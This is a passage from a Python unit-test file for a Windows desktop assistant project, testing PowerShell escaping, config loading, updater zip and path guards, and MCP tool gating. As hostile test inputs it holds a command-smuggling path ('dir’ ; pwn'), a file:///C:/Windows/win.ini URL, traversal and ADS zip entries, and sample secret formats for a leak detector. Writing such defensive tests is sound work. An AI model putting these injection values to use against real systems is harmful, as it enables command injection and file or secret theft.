                        f"[void][System.Management.Automation.Language.Parser]::ParseInput(@'\n{lit}\n'@, [ref]$t, [ref]$e)\n"
                        "Write-Output ('ERRS=' + $e.Count + ' TOKS=' + $t.Count + ' KIND=' + $t[0].Kind)\n"
                    )
                    enc = base64.b64encode(ps.encode("utf-16-le")).decode("ascii")
                    proc = subprocess.run(
                        ["powershell.exe", "-NoProfile", "-NonInteractive", "-EncodedCommand", enc],
                        capture_output=True, text=True, encoding="utf-8", errors="replace", timeout=10,
                    )
                    self.assertEqual(proc.returncode, 0, proc.stderr)
                    self.assertIn("ERRS=0 TOKS=2 KIND=StringLiteral", proc.stdout, f"{label} failed on {vec!r}: {proc.stdout}")

        # Verify _build_admin_ps_scripts escapes curly quotes inside wrapper/launcher paths
        with tempfile.TemporaryDirectory() as td:
            d = Path(td) / "dir\u2019 ; pwn"
            d.mkdir()
            inner = d / "inner.ps1"
            wrapper = d / "wrapper.ps1"
            launcher = d / "launcher.ps1"
            mod._build_admin_ps_scripts(
                "Write-Output 'ok'",
                inner,
                wrapper,
                launcher,
                d / "out.txt",
                d / "err.txt",
                d / "code.txt",
                d / "status.txt",
                r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            )
            self.assertIn("dir\u2019\u2019 ; pwn", wrapper.read_text(encoding="utf-8-sig"))
            self.assertIn("dir\u2019\u2019 ; pwn", launcher.read_text(encoding="utf-8-sig"))

    def test_config_hardening_bom_and_transient_gaming(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            cfg_path = Path(td) / "config.json"
            cfg_path.write_text(
                json.dumps({"port": 18888, "gamingMode": False, "modules": {"agyDive": True}, "disabledMcpTools": ["pc_shell"]}),
                encoding="utf-8-sig",
            )
            cfg = config.ProjectAgyConfig.load(config_path=cfg_path, legacy_config_path=None, create_if_missing=False)
            self.assertEqual(cfg.port, 18888)

            # Bad types must NOT corrupt dict/list fields
            cfg.apply_dict({
                "modules": "bad",
                "promptModules": ["bad"],
                "promptSectionTexts": None,
                "disabledMcpTools": 12345,
            })
            self.assertIsInstance(cfg.modules, dict)
            self.assertTrue(cfg.modules["agyDive"])
            self.assertIsInstance(cfg.promptModules, dict)
            self.assertIsInstance(cfg.promptSectionTexts, dict)
            self.assertEqual(cfg.disabledMcpTools, ["pc_shell"])

            # disableXhigh reports no duplicate changed keys
            ch = cfg.apply_dict({"disableXhigh": True, "voiceModel": "gemini-helium-xhigh"})
            self.assertEqual(len(ch), len(set(ch)))

            # Transient auto-gaming mode must NOT be written permanently by unrelated saves
            cfg.set_transient_gaming_mode(True)
            self.assertTrue(cfg.gamingMode)
            cfg.update({"uiLanguage": "en"}, persist=True)
            disk = json.loads(cfg_path.read_text(encoding="utf-8-sig"))
            self.assertFalse(disk["gamingMode"])
            self.assertEqual(disk["uiLanguage"], "en")

            # Switching back to "agy" edition restores standard defaults
            cfg.apply_edition_profile("agystorm")
            self.assertTrue(cfg.lowSpec and cfg.cpuOnly and cfg.disableXhigh)
            cfg.apply_edition_profile("agy")
            self.assertFalse(cfg.lowSpec or cfg.cpuOnly or cfg.disableXhigh)
            self.assertEqual(cfg.sttEngine, "tinyasr")
            self.assertEqual(cfg.wakeEngine, "tinyasr")

    def test_updater_semver_validation_and_zip_guards(self) -> None:
        import zipfile
        from unittest.mock import patch
        from core import updater as upd

        self.assertTrue(upd.is_newer("2.4.4", "2.4.4-rc.1"))
        self.assertTrue(upd.is_newer("2.4.4-rc.1", "2.4.4-beta.2"))
        self.assertTrue(upd.is_newer("2.4.4-beta.1", "2.4.4-alpha.9"))
        self.assertFalse(upd.is_newer("2.4.4-alpha.1", "2.4.4"))
        self.assertFalse(upd.is_newer("2.4.4-rc.1", "2.4.4"))

        for bad_repo in ("../foo", "foo/..", "foo/bar.", "a..b/c"):
            with self.assertRaises(ValueError):
                upd.validate_repo(bad_repo)

        with tempfile.TemporaryDirectory() as td:
            dest = Path(td) / "dest"
            dest.mkdir()
            for entry_name in ("foo:ads.txt", "CON.txt", "sub/NUL"):
                zp = Path(td) / "bad.zip"
                with zipfile.ZipFile(zp, "w") as zf:
                    zf.writestr(entry_name, "x")
                with self.assertRaises(ValueError):
                    upd._safe_extract_zip(zp, dest)

        with patch.object(upd, "_check_for_update_impl", return_value=({"ok": True, "updateAvailable": False, "latestVersion": "2.4.4"}, "")):
            res = upd.apply_update(root_dir=PROJECT_ROOT, current_version="2.4.4")
        self.assertTrue(res["ok"])
        self.assertFalse(res["updated"])

    def test_power_tools_extra_tools_and_mcp_guards(self) -> None:
        import importlib.util
        import io
        import zipfile
        from unittest.mock import patch
        from core import extra_tools, models_downloader, power_tools, state

        # ui_action requires at least one selector
        ua = power_tools.ui_action(action="click")
        self.assertFalse(ua["ok"])

        # _MEMORYSTATUSEX typo fixed
        self.assertIn("ullAvailExtendedVirtual", [f[0] for f in power_tools._MEMORYSTATUSEX._fields_])

        # service_ctl blocks non-http(s) URL schemes
        sc = power_tools.service_ctl(action="status", url="file:///C:/Windows/win.ini")
        self.assertFalse(sc["http"]["ok"])

        # log_watch handles invalid regex cleanly
        with tempfile.TemporaryDirectory() as td:
            lp = Path(td) / "a.log"
            lp.write_text("hello\n", encoding="utf-8")
            lw = power_tools.log_watch(str(lp), pattern="[unclosed", regex=True)
            self.assertFalse(lw["ok"])

            # SharedMemoryStore quarantines corrupt JSON instead of wiping silently
            sm_path = Path(td) / "mem.json"
            sm_path.write_text("{corrupt", encoding="utf-8")
            sm = power_tools.SharedMemoryStore(sm_path)
            r_sm = sm.handle(action="set", key="k", value="v")
            self.assertFalse(r_sm["ok"])
            self.assertTrue(any(p.name.startswith("mem.json.corrupt.") for p in Path(td).iterdir()))

            # ClipboardHistoryStore filters extended secret formats
            ch = power_tools.ClipboardHistoryStore
            for secret in (
                "Bearer " + "eyJhbGciOiJIUzI1NiJ9.abcdef",
                "AIza" + "SyD1234567890abcdef1234567890",
                "xoxb-" + "123456789012-abcdef",
                "AKIA" + "IOSFODNN7EXAMPLE12",
                "-----BEGIN RSA " + "PRIVATE KEY-----",
                "https://alice:" + "hunter2@example.com/repo",
            ):
                self.assertTrue(ch._is_sensitive(secret), secret)

            # archive_helper rejects symlink and NTFS ADS entries
            bad_zip = Path(td) / "sym.zip"
            zi = zipfile.ZipInfo("link")
            zi.external_attr = (0o120777 << 16)
            with zipfile.ZipFile(bad_zip, "w") as zf:
                zf.writestr(zi, "target")
            self.assertFalse(extra_tools.archive_helper("extract", str(bad_zip), str(Path(td) / "out"))["ok"])

            ads_zip = Path(td) / "ads.zip"
            with zipfile.ZipFile(ads_zip, "w") as zf:
                zf.writestr("a:b.txt", "x")
            self.assertFalse(extra_tools.archive_helper("extract", str(ads_zip), str(Path(td) / "out2"))["ok"])

            # stop_running_instance with corrupt PID must NOT delete valid runtime.json updated concurrently
            rt = Path(td) / "runtime.json"
            rt.write_text(json.dumps({"pid": "not_a_number"}), encoding="utf-8")
            self.assertFalse(state.clear_runtime(rt, only_if_raw_pid="other_bad"))
            self.assertTrue(rt.exists())
            self.assertTrue(state.clear_runtime(rt, only_if_raw_pid="not_a_number"))
            self.assertFalse(rt.exists())

            # _download_file restarts cleanly from byte 0 on HTTP 206 Content-Range mismatch
            class _Bad206(io.BytesIO):
                status = 206
                headers = {"Content-Length": "4", "Content-Range": "bytes 0-3/4"}

                def __enter__(self):
                    return self

                def __exit__(self, *args):
                    self.close()

            dl = models_downloader.ModelDownloader(td)
            dest = Path(td) / "file.bin"
            part = Path(td) / "file.bin.part"
            part.write_bytes(b"OLD!")
            with patch("core.models_downloader.urllib.request.urlopen", return_value=_Bad206(b"NEW!")):
                dl._download_file("https://example.test/f.bin", dest, "silero_vad", tmp_path=part)
            self.assertEqual(dest.read_bytes(), b"NEW!")

            # mcp._check_tool_allowed parses string "false" as disabled
            mcp_cfg = Path(td) / "mcp_cfg.json"
            mcp_cfg.write_text(json.dumps({"modules": {"agyDive": "false"}}), encoding="utf-8-sig")
            mcp_path = PROJECT_ROOT / "mcp" / "project_agy_mcp.py"
            spec = importlib.util.spec_from_file_location("project_agy_mcp_booltest", str(mcp_path))
            assert spec and spec.loader
            mod = importlib.util.module_from_spec(spec)
            spec.loader.exec_module(mod)
            with patch.dict(os.environ, {"PROJECT_AGY_CONFIG": str(mcp_cfg)}), patch.object(
                mod, "_probe_bridge_health", return_value={"online": False, "url": "http://127.0.0.1:8765"}
            ):
                blocked = mod._check_tool_allowed("tester")
            self.assertIsNotNone(blocked)
            self.assertTrue(blocked["disabled"])

    def test_v2461_legacy_geminiweb_ignored_and_updater_helpers(self) -> None:
        from core import config, updater as upd

        cfg = config.ProjectAgyConfig()
        cfg.apply_dict({"modules": {"geminiWeb": True, "agyScout": True}})
        self.assertNotIn("geminiWeb", cfg.modules)
        self.assertEqual(set(cfg.modules.keys()), {"agyDive", "agyPhone", "agyConsole", "agyQuickTask", "agyScout"})
        self.assertTrue(cfg.modules["agyScout"])

        with tempfile.TemporaryDirectory() as td:
            root = Path(td) / "app"
            stage = Path(td) / "stage"
            root.mkdir()
            stage.mkdir()
            (root / "requirements.txt").write_text("numpy==1.0\n", encoding="utf-8")
            (stage / "requirements.txt").write_text("numpy==1.0\n", encoding="utf-8")
            changed, _ = upd._requirements_changed(root, stage, edition="agy")
            self.assertFalse(changed)
            (stage / "requirements.txt").write_text("numpy==2.0\n", encoding="utf-8")
            changed, req_p = upd._requirements_changed(root, stage, edition="agy")
            self.assertTrue(changed)
            self.assertEqual(req_p, root / "requirements.txt")

            # AgyConsole sidecar sync updates allowed web assets only
            src_pulse = Path(td) / "zip" / "agy-console" / "sidecars" / "pulse"
            dst_pulse = Path(td) / "plugin" / "pulse"
            bak_dir = Path(td) / "bak"
            src_pulse.mkdir(parents=True)
            dst_pulse.mkdir(parents=True)
            (src_pulse / "index.html").write_text("v2.4.6.1", encoding="utf-8")
            (src_pulse / "ignore.exe").write_text("skip", encoding="utf-8")
            (dst_pulse / "index.html").write_text("old", encoding="utf-8")
            ok, count, err = upd._sync_agy_console_sidecar(src_pulse, dst_pulse, bak_dir)
            self.assertTrue(ok, err)
            self.assertEqual(count, 1)
            self.assertEqual((dst_pulse / "index.html").read_text(encoding="utf-8"), "v2.4.6.1")
            self.assertFalse((dst_pulse / "ignore.exe").exists())

            # build_restart_command produces detached wait-pid invocation
            (root / "project_agy.py").write_text("# stub\n", encoding="utf-8")
            cmd = upd.build_restart_command(root, edition="agystorm", wait_pid=1234, executable="pythonw.exe")
            self.assertEqual(cmd, ["pythonw.exe", str((root / "project_agy.py").resolve()), "--edition", "agystorm", "--wait-pid", "1234"])


if __name__ == "__main__":
    unittest.main(verbosity=2)
